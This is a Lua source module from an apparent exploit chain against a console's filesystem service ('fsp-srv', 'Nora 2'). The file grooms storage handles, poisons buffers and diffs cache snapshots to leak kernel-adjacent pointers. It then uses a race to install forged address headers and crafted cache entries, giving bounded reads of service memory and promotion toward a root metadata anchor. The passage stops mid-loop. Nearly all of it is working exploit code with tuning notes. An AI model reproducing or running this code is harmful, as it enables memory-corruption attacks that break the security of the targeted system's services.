-- s2_promote.lua — Neighbor Release, Address Qualification, Root Scan & Promotion

local P    = require("s2_prim")
local FS   = require("s2_fs")
local RACE = require("s2_race")

local M = {}

local math_floor = math.floor
local math_min   = math.min
local math_max   = math.max
local math_abs   = math.abs
local str_byte   = string.byte
local str_char   = string.char
local str_sub    = string.sub
local str_rep    = string.rep
local str_format = string.format
local tbl_concat = table.concat

local POISON_16  = str_rep(str_char(0xA5), 16)

function M.prepare_release_neighbors(rt, fs, setup, config, alias_res, log_fn)
    local function log(msg) if log_fn then log_fn(msg) end end
    if not alias_res.candidateHandle or alias_res.candidateHandle == 0 or not alias_res.aliasInstalled then
        return {ok = true, extraStorages = {}, owners = {}}
    end

    local owners, seen = {}, {}
    local function add_owner(handle, name)
        if handle and handle ~= 0 and handle ~= alias_res.candidateHandle and not seen[handle] then
            seen[handle] = true
            owners[#owners + 1] = {handle = handle, name = name}
        end
    end

    add_owner(setup.handles.pinHandle, "pin")
    add_owner(setup.handles.auxiliaryStorageHandle, "aux")
    if #owners == 0 then
        add_owner(setup.handles.storageHandle, "storage")
    end

    setup.handles.extraStorages = {}
    setup.handles.leakOwners = owners
    local names = {}
    for i = 1, #owners do names[i] = owners[i].name end
    log(str_format("LEAK: combined owners=%d [%s]", #owners, tbl_concat(names, ",")))
    return {ok = true, extraStorages = {}, owners = owners}
end

local function find_effective_end(rt, buf_addr, cache_read_size, control_size)
    local last16 = rt.rd(buf_addr + cache_read_size - 16, 16)
    if last16 ~= POISON_16 then return cache_read_size end
    local lo, hi = control_size, cache_read_size
    while lo < hi do
        local mid = math_floor((lo + hi) / 16) * 8
        if rt.rd(buf_addr + mid, 8) == P.POISON_A5_8 then
            hi = mid
        else
            lo = mid + 8
        end
    end
    return lo
end

function M.release_neighbors_and_find_pointers(rt, fs, setup, config, alias_res, log_fn)
    local function log(msg) if log_fn then log_fn(msg) end end
    local candidate_handle = alias_res.candidateHandle
    local prime_hex        = alias_res.primeHex
    local stor_sz           = config.STORAGE_SIZE or 0x40000000
    local owners            = setup.handles.leakOwners or {}
    if #owners == 0 then
        if setup.handles.pinHandle and setup.handles.pinHandle ~= 0 and
           setup.handles.pinHandle ~= candidate_handle then
            owners[#owners + 1] = {handle = setup.handles.pinHandle, name = "pin"}
        end
        if setup.handles.auxiliaryStorageHandle and setup.handles.auxiliaryStorageHandle ~= 0 and
           setup.handles.auxiliaryStorageHandle ~= candidate_handle then
            owners[#owners + 1] = {handle = setup.handles.auxiliaryStorageHandle, name = "aux"}
        end
    end

    local groom_blocks = tonumber(_G.S2_GROOM_BLOCKS or 128) or 128
    if groom_blocks < 1 then groom_blocks = 1 end
    if groom_blocks > 512 then groom_blocks = 512 end
    local groom_rounds = tonumber(_G.S2_GROOM_ROUNDS or 3) or 3
    if groom_rounds < 1 then groom_rounds = 1 end
    if groom_rounds > 4 then groom_rounds = 4 end

    local stats = {
        snapshots = 0, changed = 0, changedBlocks = 0, pointerLike = 0, rangeRejected = 0,
        alignRejected = 0, low24Rejected = 0, strengthRejected = 0,
        prefixMismatch = 0, readErrors = 0
    }

    local buf_prev = rt.alloc_page(config.CACHE_READ_SIZE + 0x2000)
    local buf_cur  = rt.alloc_page(config.CACHE_READ_SIZE + 0x2000)
    local prime_buf = rt.alloc_page(0x1000)
    local pointer_candidates, candidate_seen = {}, {}

    local function has_strong()
        for i = 1, #pointer_candidates do
            if pointer_candidates[i].strength == 3 and pointer_candidates[i].changedLink then
                return true
            end
        end
        return false
    end

    local function all_zero(s)
        if not s or #s == 0 then return true end
        return s:match("^%z*$") ~= nil
    end

    local function scan_diff(prev_buf, cur_buf, prev_end, cur_end, round_idx, round_name)
        local eff_end = math_min(prev_end, cur_end)
        local off = config.CONTROL_SIZE
        local round_changed_blocks, round_changed_words, round_pointer, round_strength = 0, 0, 0, 0
        local round_samples, max_samples = {}, 8
        local function scan_block(prev_block, cur_block, block_off, take)
            if prev_block == cur_block then return end
            round_changed_blocks = round_changed_blocks + 1
            stats.changedBlocks = stats.changedBlocks + 1
            local rel = 0
            while rel + 8 <= take do
                local prev8 = str_sub(prev_block, rel + 1, rel + 8)
                local cur8  = str_sub(cur_block, rel + 1, rel + 8)
                if prev8 ~= cur8 then
                    round_changed_words = round_changed_words + 1
                    stats.changed = stats.changed + 1
                    local c_val = P.u64(cur8, 0)
                    -- Read-only diagnostics: keep the first few raw
                    -- (offset, prev -> cur) values so a ptrLike=0 round can
                    -- be classified without changing any filter.
                    if #round_samples < max_samples then
                        round_samples[#round_samples + 1] = str_format("0x%x:0x%x->0x%x",
                            block_off + rel, P.u64(prev8, 0), c_val)
                    end
                    -- Match FS.is_canonical_pointer: Nora 2 allocator pools
                    -- can live below the legacy 64 GiB Seedsow lower bound.
                    local is_ptr = (c_val >= 0x100000000 and c_val < 549755813888)
                    local is_aligned = is_ptr and ((c_val % 0x4000) == 0)
                    local low24_ok = is_ptr and ((c_val % 0x1000000) ~= 0)
                    if not is_ptr then stats.rangeRejected = stats.rangeRejected + 1 end
                    if is_ptr and not is_aligned then stats.alignRejected = stats.alignRejected + 1 end
                    if is_ptr and not low24_ok then stats.low24Rejected = stats.low24Rejected + 1 end
                    if is_ptr and is_aligned and low24_ok then
                        stats.pointerLike = stats.pointerLike + 1
                        round_pointer = round_pointer + 1
                        local changed_header = 0
                        for _, hsz in ipairs({8, 0x10, 0x18, 0x20, 0x28}) do
                            if rel + hsz <= take and
                               str_sub(prev_block, rel + hsz + 1, take) ==
                               str_sub(cur_block, rel + hsz + 1, take) then
                                changed_header = hsz
                                break
                            end
                        end
                        local tail_match = (changed_header > 0)
                        local tail_end = math_min(rel + 64, take)
                        local zero_tail = all_zero(str_sub(cur_block, rel + 9, tail_end))
                        local zero_after_32 = all_zero(str_sub(cur_block, rel + 33, take))
                        local strength = 0
                        if tail_match then
                            strength = 3
                        elseif zero_tail then
                            strength = 2
                        elseif zero_after_32 then
                            strength = 1
                        end
                        if strength > 0 then
                            local abs_off = block_off + rel
                            local key = tostring(round_idx) .. ":" .. tostring(abs_off)
                            if not candidate_seen[key] then
                                candidate_seen[key] = true
                                round_strength = round_strength + 1
                                pointer_candidates[#pointer_candidates + 1] = {
                                    offset        = abs_off,
                                    target        = c_val,
                                    previous      = P.u64(prev8, 0),
                                    round         = round_idx,
                                    neighbor      = round_name,
                                    changedLink   = tail_match,
                                    changedHeader = changed_header,
                                    zeroTail      = zero_tail,
                                    zeroAfter32   = zero_after_32,
                                    strength      = strength
                                }
                            end
                        else
                            stats.strengthRejected = stats.strengthRejected + 1
                        end
                    end
                end
                rel = rel + 8
            end
        end
        if _G.S2_FAST_READ == true then
            -- v1.3.6 candidate: copy 0x40000 bytes (16 buckets) per rt.rd
            -- instead of 0x4000, and slice buckets in Lua only when a chunk
            -- differs.  Same comparisons, offsets and candidate filters as
            -- the default per-bucket loop below.
            local SCAN_CHUNK = 0x40000
            while off + 8 <= eff_end do
                local take = math_min(SCAN_CHUNK, eff_end - off)
                local prev_chunk = rt.rd(prev_buf + off, take)
                local cur_chunk  = rt.rd(cur_buf + off, take)
                if prev_chunk ~= cur_chunk then
                    local boff = 0
                    while boff < take do
                        local btake = math_min(config.CONTROL_SIZE, take - boff)
                        scan_block(str_sub(prev_chunk, boff + 1, boff + btake),
                                   str_sub(cur_chunk, boff + 1, boff + btake),
                                   off + boff, btake)
                        boff = boff + btake
                    end
                end
                off = off + take
            end
        else
            while off + 8 <= eff_end do
                local take = math_min(config.CONTROL_SIZE, eff_end - off)
                scan_block(rt.rd(prev_buf + off, take), rt.rd(cur_buf + off, take), off, take)
                off = off + config.CONTROL_SIZE
            end
        end
        log(str_format("LEAK: round=%s prevEnd=0x%x curEnd=0x%x eff=0x%x changedBlocks=%d changedWords=%d ptrLike=%d kept=%d",
            tostring(round_name), prev_end, cur_end, eff_end, round_changed_blocks, round_changed_words,
            round_pointer, round_strength))
        if #round_samples > 0 then
            log("LEAK: change samples round=" .. tostring(round_name) .. " " ..
                tbl_concat(round_samples, " "))
        end
    end

    local function prime_owners(base, round_idx, round_owners)
        round_owners = round_owners or owners
        for oi = 1, #round_owners do
            local owner = round_owners[oi]
            for bi = 0, groom_blocks - 1 do
                local off = base + ((oi - 1) * groom_blocks + bi) * config.CONTROL_SIZE
                if off ~= config.ALIAS_OFFSET and (off + config.CONTROL_SIZE) <= stor_sz then
                    local er = fs.ipc_storage_read(owner.handle, off, 16, prime_buf)
                    if er.error ~= 0 then
                        log(str_format("LEAK: prime failed round=%d owner=%s off=0x%x err=0x%x",
                            round_idx, owner.name, off, er.error or 0))
                        return false
                    end
                end
            end
            rt.memset(prime_buf, 0xA5, 16)
            local keep = fs.ipc_storage_read(candidate_handle, config.ALIAS_OFFSET, 16, prime_buf)
            if keep.error ~= 0 or P.hex(rt.rd(prime_buf, 16)) ~= prime_hex then
                stats.prefixMismatch = stats.prefixMismatch + 1
                log(str_format("LEAK: prefix changed while priming round=%d owner=%s",
                    round_idx, owner.name))
                return false
            end
        end
        return true
    end

    -- Read-only diagnostic (mirrors CivSwitchFS "WINDOW SCORE"): samples the
    -- first 0x40000 bytes of the aliased window for fsp-srv cache-structure
    -- signatures (0x4000 block caps, 0x5A0 bucket tables, aligned block
    -- pointers). A window inside the cache metadata scores caps/tables/
    -- blockPtrs; a window that landed on content bytes scores almost none.
    -- Observation only: no decision reads this line.
    local WINDOW_SCORE_BYTES  = 0x40000
    local WINDOW_SCORE_STRIDE = 0x10
    local function score_window(buf_addr, end_off, tag)
        local span = math_min(end_off - config.CONTROL_SIZE, WINDOW_SCORE_BYTES)
        if span < 8 then
            log(str_format("LEAK: window score %s sampled=0x0 (empty)", tag))
            return
        end
        local s = rt.rd(buf_addr + config.CONTROL_SIZE, span)
        local words, caps, tables, ptrs, block_ptrs = 0, 0, 0, 0, 0
        local i = 0
        while i + 8 <= #s do
            local v = P.u64(s, i)
            words = words + 1
            if v == 0x4000 then caps = caps + 1
            elseif v == 0x5A0 then tables = tables + 1 end
            if v >= 0x100000000 and v < 549755813888 then
                ptrs = ptrs + 1
                if (v % 0x4000) == 0 then block_ptrs = block_ptrs + 1 end
            end
            i = i + WINDOW_SCORE_STRIDE
        end
        log(str_format("LEAK: window score %s sampled=0x%x words=%d caps=%d tables=%d ptrs=%d blockPtrs=%d",
            tag, #s, words, caps, tables, ptrs, block_ptrs))
    end

    local function run_release_round(round_idx, round_name, round_owners, base, do_prime)
        if #round_owners == 0 then
            log("LEAK: no content-storage owners available")
            return false
        end
        if do_prime and not prime_owners(base, round_idx, round_owners) then
            return false
        end

        rt.memset(buf_prev, 0xA5, config.CACHE_READ_SIZE)
        local rp = fs.ipc_storage_read(candidate_handle, config.ALIAS_OFFSET,
            config.CACHE_READ_SIZE, buf_prev)
        if rp.error ~= 0 then stats.readErrors = stats.readErrors + 1; return false end
        local prefix_before = P.hex(rt.rd(buf_prev, 16))
        local prev_end = find_effective_end(rt, buf_prev, config.CACHE_READ_SIZE, config.CONTROL_SIZE)
        log(str_format("LEAK: round=%d before prefixMatch=%s prevEnd=0x%x base=0x%x owners=%d blocks=%d",
            round_idx, tostring(prefix_before == prime_hex), prev_end, base, #round_owners,
            do_prime and groom_blocks or 0))
        if prefix_before ~= prime_hex or prev_end <= config.CONTROL_SIZE then
            stats.prefixMismatch = stats.prefixMismatch + 1
            return false
        end
        if round_idx <= 1 then
            score_window(buf_prev, prev_end, round_name)
        end

        local invalidated = true
        for oi = 1, #round_owners do
            local owner = round_owners[oi]
            local inv_rc = fs.ipc_storage_invalidate(owner.handle, 0, stor_sz)
            log(str_format("LEAK: invalidate round=%d owner=%s handle=0x%x rc=0x%x",
                round_idx, owner.name, owner.handle, inv_rc or 0))
            if inv_rc ~= 0 then invalidated = false end
        end
        if not invalidated then return false end

        rt.memset(buf_cur, 0xA5, config.CACHE_READ_SIZE)
        local rn = fs.ipc_storage_read(candidate_handle, config.ALIAS_OFFSET,
            config.CACHE_READ_SIZE, buf_cur)
        if rn.error ~= 0 then stats.readErrors = stats.readErrors + 1; return false end
        local prefix_after = P.hex(rt.rd(buf_cur, 16))
        if prefix_after ~= prime_hex then
            stats.prefixMismatch = stats.prefixMismatch + 1
            log(str_format("LEAK: round=%d after prefixMismatch", round_idx))
            return false
        end
        local cur_end = find_effective_end(rt, buf_cur, config.CACHE_READ_SIZE, config.CONTROL_SIZE)
        stats.snapshots = stats.snapshots + 1
        scan_diff(buf_prev, buf_cur, prev_end, cur_end, round_idx, round_name)
        return true
    end

    local initial_owners, initial_seen = {}, {}
    for _, spec in ipairs({
        {handle = setup.handles.storageHandle, name = "storage"},
        {handle = setup.handles.pinHandle, name = "pin"},
        {handle = setup.handles.auxiliaryStorageHandle, name = "aux"},
    }) do
        if spec.handle and spec.handle ~= 0 and spec.handle ~= candidate_handle and
           not initial_seen[spec.handle] then
            initial_seen[spec.handle] = true
            initial_owners[#initial_owners + 1] = spec
        end
    end
    if not has_strong() and #initial_owners > 0 then
        run_release_round(0, "initial-release", initial_owners, 0, false)
    end

    local bases = {}
    for ri = 0, groom_rounds - 1 do
        bases[#bases + 1] = ri * config.ALIAS_OFFSET
    end

    for ri = 1, #bases do
        -- Always run combined-0 even when initial-release produced a strong
        -- candidate. Nora 2's initial-only hits have repeatedly resolved to
        -- non-root pools (metadata links=0), while combined-0 yields the
        -- candidate set that reaches the real metadata anchor.
        if ri > 1 and has_strong() then break end
        if not run_release_round(ri, "combined-" .. tostring(ri - 1), owners, bases[ri], true) then
            break
        end
    end

    -- Optional blind resweep (CivSwitchFS 1.7.8 BLIND_RESWEEP_ATTEMPTS):
    -- when every round above came back with 0 candidates, run N extra
    -- release sweeps on fresh owner offsets without firing any wave or
    -- opening/closing handles. Default 0 = skipped (original behavior).
    local resweep_count = math_floor(tonumber(_G.S2_BLIND_RESWEEP or 0) or 0)
    if resweep_count < 0 then resweep_count = 0 end
    if resweep_count > 2 then resweep_count = 2 end
    if #pointer_candidates == 0 and resweep_count > 0 and #owners > 0 and stats.prefixMismatch == 0 then
        for si = 1, resweep_count do
            if has_strong() then break end
            local next_idx = groom_rounds + si
            local base = ((groom_rounds - 1) + si) * config.ALIAS_OFFSET
            if not run_release_round(next_idx, "resweep-" .. tostring(si), owners, base, true) then
                log(str_format("LEAK: resweep-%d stopped early (prefix/read check failed)", si))
                break
            end
        end
    end

    table.sort(pointer_candidates, function(a, b)
        if a.strength ~= b.strength then return a.strength > b.strength end
        if a.target ~= b.target then return a.target < b.target end
        return a.offset < b.offset
    end)

    if #pointer_candidates > 0 then
        local best = pointer_candidates[1]
        local h_str = (best.changedHeader and best.changedHeader > 0)
            and ((best.changedHeader == 8) and "8" or str_format("0x%x", best.changedHeader))
            or (best.zeroTail and "zeroTail" or "zeroAfter32")
        log(str_format("LEAK: %d pointer candidates (best=0x%x hdr=%s strength=%d)",
            #pointer_candidates, best.target, h_str, best.strength))
    else
        log("LEAK: 0 pointer candidates found")
    end
    log(str_format("LEAK: stats snapshots=%d changed=%d changedBlocks=%d ptrLike=%d kept=%d rejects[range=%d align=%d low24=%d strength=%d prefix=%d read=%d]",
        stats.snapshots, stats.changed, stats.changedBlocks, stats.pointerLike, #pointer_candidates,
        stats.rangeRejected, stats.alignRejected, stats.low24Rejected,
        stats.strengthRejected, stats.prefixMismatch, stats.readErrors))
    return {ok = true, pointerCandidates = pointer_candidates}
end

-- ---------------------------------------------------------------------------
-- 2. Cache-Mapped Bounded Read & Bucket Period Qualification
-- ---------------------------------------------------------------------------
function M.read_fs_address_bytes(rt, fs, config, address_plan, candidate_handle, address, length, output_buf, allowed_window)
    local allowed_start = allowed_window and allowed_window.start
        or (address_plan and address_plan.lowerWindow and address_plan.lowerWindow.proposedStart) or 0
    local allowed_end   = allowed_window and allowed_window["end"]
        or (address_plan and (address_plan.target + config.CONTROL_SIZE)) or 0

    if not address or not length or length <= 0 or not address_plan or not address_plan.lowerWindow or
       address < allowed_start or (address + length) > allowed_end then
        return {ok = false, error = "address outside bounded window"}
    end

    local chunks = {}
    local cur_addr = address
    local remaining = length
    while remaining > 0 do
        local file_off = cur_addr - address_plan.addressBias
        local bucket_idx = (math_floor(file_off / config.CONTROL_SIZE) * config.CONTROL_SIZE) % config.ROOT_CAPTURE_CHUNK
        local req_off, prefix, take
        if bucket_idx == 0 then
            req_off = file_off
            prefix  = 0
            take    = math_min(remaining, config.ROOT_CAPTURE_CHUNK)
        else
            req_off = math_floor(file_off / config.ROOT_CAPTURE_CHUNK) * config.ROOT_CAPTURE_CHUNK
            prefix  = file_off - req_off
            take    = math_min(remaining, config.ROOT_CAPTURE_CHUNK - prefix)
        end
        local req_size = prefix + take
        if req_off < 0 or req_size <= 0 or (req_off + req_size) > address_plan.storageSize then
            return {ok = false, error = "aligned read outside IStorage"}
        end

        rt.memset(output_buf, 0xA5, req_size)
        local rep = fs.ipc_storage_read(candidate_handle, req_off, req_size, output_buf)
        if rep.error ~= 0 then
            return {ok = false, fatal = true, error = "IStorage::Read=" .. P.hex32(rep.error)}
        end
        if _G.S2_FAST_READ == true then
            -- v1.3.6 candidate: copy the chunk once and test the Lua string
            -- against the poison pattern.  Same check as
            -- has_byte_different_fast(output_buf + prefix, take, 0xA5), but
            -- 1 rd instead of 1 + ceil(take / 0x1000).
            local chunk = rt.rd(output_buf + prefix, take)
            if rt.str_all_equal(chunk, 0xA5) then
                return {ok = false, fatal = true, error = "read window remained poison"}
            end
            chunks[#chunks + 1] = chunk
        else
            if not rt.has_byte_different_fast(output_buf + prefix, take, 0xA5) then
                return {ok = false, fatal = true, error = "read window remained poison"}
            end
            chunks[#chunks + 1] = rt.rd(output_buf + prefix, take)
        end
        cur_addr  = cur_addr + take
        remaining = remaining - take
    end
    local str = tbl_concat(chunks)
    return {ok = true, str = str, buffer = output_buf}
end

function M.qualify_cache_bucket_period(rt, fs, setup, config, campaign_state, candidate_handle, prime_hex, log_fn, should_stop, ctrl_pre)
    local function log(msg) if log_fn then log_fn(msg) end end
    local ctrl_error = ctrl_pre and ctrl_pre.error or 0
    local ctrl_hex = ctrl_pre and ctrl_pre.hex or ""
    if not ctrl_pre then
        local ctrl_buf = rt.alloc_page(0x1000)
        rt.memset(ctrl_buf, 0xA5, 16)
        local ctrl = fs.ipc_storage_read(setup.handles.storageHandle, 0x28000, 16, ctrl_buf)
        ctrl_error = ctrl.error or 0
        ctrl_hex = (ctrl.error == 0) and P.hex(rt.rd(ctrl_buf, 16)) or ""
    end
    log(str_format("PERIOD: ctrlRead error=0x%x hex=%s", ctrl_error, ctrl_hex))
    if ctrl_error ~= 0 then return false end

    local p1 = RACE.install_address_header(rt, fs, setup, config, campaign_state,
        {0xC2, 0x80, 0x02}, "cache-period-prefix", log_fn, should_stop, 2)
    log(str_format("PERIOD: prefix install ok=%s waves=%d",
        tostring(p1.ok), p1.wavesTotal or 0))
    if not p1.ok then return false end
    local after_p1 = rt.alloc_page(0x1000)
    rt.memset(after_p1, 0xA5, 16)
    local rp1 = fs.ipc_storage_read(candidate_handle, 0x28000, 16, after_p1)
    log(str_format("PERIOD: after-prefix candidate error=0x%x hex=%s matchPrime=%s",
        rp1.error or 0, (rp1.error == 0) and P.hex(rt.rd(after_p1, 16)) or "",
        tostring(rp1.error == 0 and P.hex(rt.rd(after_p1, 16)) == prime_hex)))

    local p2 = RACE.install_address_header(rt, fs, setup, config, campaign_state,
        {}, "cache-period-zero", log_fn, should_stop, 2)
    log(str_format("PERIOD: zero install ok=%s waves=%d",
        tostring(p2.ok), p2.wavesTotal or 0))
    if not p2.ok then return false end
    local after_p2 = rt.alloc_page(0x1000)
    rt.memset(after_p2, 0xA5, 16)
    local rp2 = fs.ipc_storage_read(candidate_handle, 0x28000, 16, after_p2)
    log(str_format("PERIOD: after-zero candidate error=0x%x hex=%s matchPrime=%s",
        rp2.error or 0, (rp2.error == 0) and P.hex(rt.rd(after_p2, 16)) or "",
        tostring(rp2.error == 0 and P.hex(rt.rd(after_p2, 16)) == prime_hex)))

    local period_buf = rt.alloc_page(0x1000)
    rt.memset(period_buf, 0xA5, 16)
    local pr = fs.ipc_storage_read(candidate_handle, 0x28000, 16, period_buf)
    local p_hex = (pr.error == 0) and P.hex(rt.rd(period_buf, 16)) or ""
    log(str_format("PERIOD: candidateRead error=0x%x hex=%s match=%s",
        pr.error or 0, p_hex, tostring(pr.error == 0 and p_hex == prime_hex)))
    return pr.error == 0 and p_hex == prime_hex
end

require("s2_scan").attach(M)

local function make_cache_entry_str(offset, address)
    local s = str_rep("\0", 0x30)
    s = P.put_u64(s, 0x00, offset)
    s = P.put_u64(s, 0x08, 0x4000)
    s = P.put_u8(s,  0x10, 1)
    s = P.put_u8(s,  0x11, 1)
    s = P.put_u8(s,  0x12, 1)
    s = P.put_u64(s, 0x20, address)
    s = P.put_u64(s, 0x28, 0x4000)
    return s
end

function M.qualify_and_promote(rt, fs, setup, config, campaign_state, alias_res, pointer_candidates, log_fn, should_stop)
    local function log(msg) if log_fn then log_fn(msg) end end
    local candidate_handle = alias_res.candidateHandle
    local prime_hex        = alias_res.primeHex

    local known, seen_targets = {}, {}
    local all_targets = {}
    for _, pc in ipairs(pointer_candidates) do
        all_targets[#all_targets + 1] = pc.target
        if pc.strength == 3 and pc.changedLink and not seen_targets[pc.target] then
            seen_targets[pc.target] = true
            known[#known + 1] = pc
        end
    end
    table.sort(known, function(a, b)
        return a.target < b.target
    end)
    if #known == 0 then
        return {ok = false, failureReason = "no-strength-3-changed-link-target"}
    end

    local storage_size = config.STORAGE_SIZE
    local function build_candidate_plans(cycle)
        local plans = {}
        for i = 1, math_min(#known, config.MAX_ADDRESS_CANDIDATES) do
            local ok_p, plan = pcall(FS.build_lower_window_plan, known[i].target, storage_size, cycle, all_targets)
            if ok_p and plan then
                local enc = fs.check_address_header_encoding(plan.bytes, setup.handles.savedHandle)
                if enc.ok then
                    plans[#plans + 1] = {candidate = known[i], plan = plan}
                end
            end
        end
        return plans
    end

    local address_cycle = 0x28000
    local candidate_plans = build_candidate_plans(address_cycle)
    if #candidate_plans == 0 then
        return {ok = false, failureReason = "no-valid-address-plans"}
    end

    local function requalify_alias()
        log("ALIAS_REQUAL: start")
        local alias_offset_bytes = P.str_to_bytes(P.u64s(config.ALIAS_OFFSET))
        local res = RACE.install_address_header(rt, fs, setup, config, campaign_state,
            alias_offset_bytes, "cache-address-alias", log_fn, should_stop, 2)
        if not res.ok then
            log(str_format("ALIAS_REQUAL: install failed waves=%d", res.wavesTotal or 0))
            return false
        end
        local vbuf = rt.alloc_page(0x1000)
        rt.memset(vbuf, 0xA5, 16)
        local vr = fs.ipc_storage_read(candidate_handle, config.ALIAS_OFFSET, 16, vbuf)
        local obs = (vr.error == 0) and P.hex(rt.rd(vbuf, 16)) or ""
        log(str_format("ALIAS_REQUAL: candidate error=0x%x hex=%s selected=%s",
            vr.error or 0, obs, tostring(obs == prime_hex)))
        if obs ~= prime_hex then return false end
        local inv_rc = fs.ipc_storage_invalidate(candidate_handle, 0, storage_size)
        log(str_format("ALIAS_REQUAL: invalidate rc=0x%x", inv_rc or 0))
        if inv_rc ~= 0 then return false end
        rt.memset(vbuf, 0xA5, 16)
        local pr = fs.ipc_storage_read(candidate_handle, 0, 16, vbuf)
        local phex = (pr.error == 0) and P.hex(rt.rd(vbuf, 16)) or ""
        log(str_format("ALIAS_REQUAL: restored error=0x%x hex=%s match=%s",
            pr.error or 0, phex, tostring(phex == prime_hex)))
        return pr.error == 0 and phex == prime_hex
    end

    -- Phase 1 (Round 30): on Nora 2 every promotion so far has read the same
    -- raw storage bytes at 0x28000 (matchPrime=false), so the 4 probe waves
    -- always fall through to the 0x500000 bucket cycle.  With
    -- _G.S2_SKIP_PERIOD_PROBE=true those waves are skipped and the same
    -- fallback path runs directly: requalify alias, invalidate, verify the
    -- canonical read, then build the 0x500000 plans.
    local skip_period_probe = (_G.S2_SKIP_PERIOD_PROBE == true)
    local period_ctrl_pre = nil
    if skip_period_probe then
        log("PERIOD: probe skipped (_G.S2_SKIP_PERIOD_PROBE); using 0x500000 bucket period")
    else
        local period_ctrl_buf = rt.alloc_page(0x1000)
        rt.memset(period_ctrl_buf, 0xA5, 16)
        local period_ctrl = fs.ipc_storage_read(setup.handles.storageHandle, 0x28000, 16, period_ctrl_buf)
        period_ctrl_pre = {
            error = period_ctrl.error or 0,
            hex = (period_ctrl.error == 0) and P.hex(rt.rd(period_ctrl_buf, 16)) or "",
        }
        log(str_format("PERIOD: pre-requal ctrlRead error=0x%x hex=%s",
            period_ctrl_pre.error, period_ctrl_pre.hex))
    end

    -- Phase 1 (Round 31): discovery ends by re-reading the alias prefix, so
    -- when _G.S2_SKIP_ALIAS_REQUAL=true the 3-step x 2-copy reinstall (6
    -- waves) is skipped after confirming the alias readback is already
    -- selected.  A mismatch falls back to the original reinstall path.
    local skip_alias_requal = (_G.S2_SKIP_ALIAS_REQUAL == true)
    local requal_ok = true
    if skip_alias_requal then
        local svbuf = rt.alloc_page(0x1000)
        rt.memset(svbuf, 0xA5, 16)
        local svr = fs.ipc_storage_read(candidate_handle, config.ALIAS_OFFSET, 16, svbuf)
        local sobs = (svr.error == 0) and P.hex(rt.rd(svbuf, 16)) or ""
        if sobs == prime_hex then
            log("ALIAS_REQUAL: skipped (_G.S2_SKIP_ALIAS_REQUAL); alias readback already selected")
        else
            log(str_format("ALIAS_REQUAL: skipped probe mismatch hex=%s; falling back to install", sobs))
            requal_ok = requalify_alias()
        end
    else
        requal_ok = requalify_alias()
    end
    if not requal_ok then
        return {ok = false, failureReason = "alias-requalification-failed"}
    end

    local period_ok = false
    if not skip_period_probe then
        alias_res.activeReadOffset = 0x28000
        period_ok = M.qualify_cache_bucket_period(rt, fs, setup, config, campaign_state, candidate_handle, prime_hex, log_fn, should_stop, period_ctrl_pre)
    end
    if not period_ok and campaign_state and campaign_state.copyCommitUnconfirmed == true then
        return {ok = false, failureReason = "commit-not-confirmed"}
    end
    if not period_ok then
        log("PERIOD: 0x28000 unqualified; trying 0x500000 bucket period")
        local inv_rc = fs.ipc_storage_invalidate(candidate_handle, 0, storage_size)
        local vbuf = rt.alloc_page(0x1000)
        rt.memset(vbuf, 0xA5, 16)
        local vr = fs.ipc_storage_read(candidate_handle, 0, 16, vbuf)
        local restored = (vr.error == 0) and P.hex(rt.rd(vbuf, 16)) or ""
        log(str_format("PERIOD: fallback cleanup invalidate=0x%x prefix=%s restore=%s",
            inv_rc or 0, restored, tostring(restored == prime_hex)))
        if inv_rc ~= 0 or restored ~= prime_hex then
            return {ok = false, failureReason = "cache-bucket-period-unqualified"}
        end
        address_cycle = 0x500000
        candidate_plans = build_candidate_plans(address_cycle)
        if #candidate_plans == 0 then
            return {ok = false, failureReason = "cache-bucket-period-unqualified"}
        end
    end
    alias_res.activeReadOffset = address_cycle

    local capture_buf = rt.alloc_page(config.ROOT_CAPTURE_CHUNK + 0x2000)
    local ord_buf     = rt.alloc_page(config.CONTROL_SIZE + 0x1000)
    local buf_a       = rt.alloc_page(config.CONTROL_SIZE + 0x1000)
    local buf_b       = rt.alloc_page(config.CONTROL_SIZE + 0x1000)

    local verified_root = nil
    local active_plan   = nil

    -- Read-only scans get a wall-clock budget on top of the MINUS check (writes do not).
    -- This budget is shared across every entry in candidate_plans inspected below.
    -- Since the groom loop above always runs combined-0 even after a strong initial
    -- hit, candidate counts have grown (4 candidates already used ~32.7s of the old
    -- fixed 45s default) -- scale the budget with candidate count so later, possibly
    -- real, candidates aren't starved by earlier ones.
    local scan_budget_ms = math.max(45000, #candidate_plans * 12000)
    local scan_should_stop = M.make_scan_stop(rt, should_stop, scan_budget_ms)

    for ai = 1, #candidate_plans do
        if should_stop and should_stop() then break end
        local plan = candidate_plans[ai].plan
        log(str_format("PROMOTE: candidate %d/%d target=0x%x planOffset=0x%x",
            ai, #candidate_plans, candidate_plans[ai].candidate.target, plan.readOffset))
        rt.memset(ord_buf, 0xA5, config.CONTROL_SIZE)
        if fs.ipc_storage_read(setup.handles.storageHandle, plan.readOffset, config.CONTROL_SIZE, ord_buf).error ~= 0 then
            log(str_format("PROMOTE: candidate %d ordinary read failed", ai))
            break
        end
        alias_res.activeReadOffset = plan.readOffset
        local hc = RACE.install_address_header(rt, fs, setup, config, campaign_state,
            plan.bytes, "cache-address-" .. ai, log_fn, should_stop)
        if not hc.ok or not campaign_state.workerStateSafe then
            return {ok = false, failureReason = "address-header-install-failed"}
        end
        active_plan = plan
        rt.memset(buf_a, 0xA5, config.CONTROL_SIZE)
        rt.memset(buf_b, 0x5A, config.CONTROL_SIZE)
        local ra = fs.ipc_storage_read(candidate_handle, plan.readOffset, config.CONTROL_SIZE, buf_a)
        local rb = fs.ipc_storage_read(candidate_handle, plan.readOffset, config.CONTROL_SIZE, buf_b)
        local stable     = (ra.error == 0 and rb.error == 0 and rt.buffers_equal_fast(buf_a, buf_b, config.CONTROL_SIZE))
        local differs    = (ra.error == 0 and not rt.buffers_equal_fast(buf_a, ord_buf, config.CONTROL_SIZE))
        local non_poison = (ra.error == 0 and rt.has_byte_different_fast(buf_a, config.CONTROL_SIZE, 0xA5))
        log(str_format("PROMOTE: candidate %d stable=%s differs=%s nonPoison=%s ra=0x%x rb=0x%x",
            ai, tostring(stable), tostring(differs), tostring(non_poison),
            ra.error or 0, rb.error or 0))

        if stable and differs and non_poison then
            local md = M.discover_metadata_anchors(rt, fs, config, plan, candidate_handle, capture_buf, log_fn, scan_should_stop)
            log(str_format("PROMOTE: candidate %d anchors=%d metadataErr=%s",
                ai, #(md.anchors or {}), tostring(md.error)))
            if md.aborted then return {ok = false, failureReason = "scan-aborted"} end
            for mi = 1, #(md.anchors or {}) do
                local anchor = md.anchors[mi]
                local page   = anchor.window.address
                local pts    = {}
